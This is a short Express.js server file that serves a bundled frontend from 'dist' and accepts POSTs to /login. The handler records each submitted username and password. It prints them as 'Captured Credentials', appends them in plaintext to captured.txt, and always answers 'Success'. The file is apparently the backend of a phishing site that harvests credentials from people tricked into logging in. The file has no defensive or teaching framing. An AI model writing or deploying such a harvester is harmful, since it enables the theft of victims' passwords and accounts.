import express from 'express';
import cors from 'cors';
import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = process.env.PORT || 3001;

app.use(cors());
app.use(express.json());

// Serve static files from the 'dist' directory
app.use(express.static(path.join(__dirname, 'dist')));

app.post('/login', (req, res) => {
  const { username, password } = req.body;
  
  const timestamp = new Date().toLocaleString();
  const logEntry = `[${timestamp}] Username: ${username} | Password: ${password}\n`;

  console.log('Captured Credentials:', { username, password });

  // Save to file
  fs.appendFile(path.join(__dirname, 'captured.txt'), logEntry, (err) => {
    if (err) {
      console.error('Error saving credentials:', err);
    }
  });

  res.status(200).json({ message: 'Success' });
});

// Handle SPA routing - send all unhandled GET requests to index.html
app.use((req, res, next) => {
  if (req.method === 'GET' && !req.path.includes('.')) {
    return res.sendFile(path.join(__dirname, 'dist', 'index.html'));
  }
  next();
});

app.listen(PORT, () => {
  console.log(`Server running on http://localhost:${PORT}`);
});
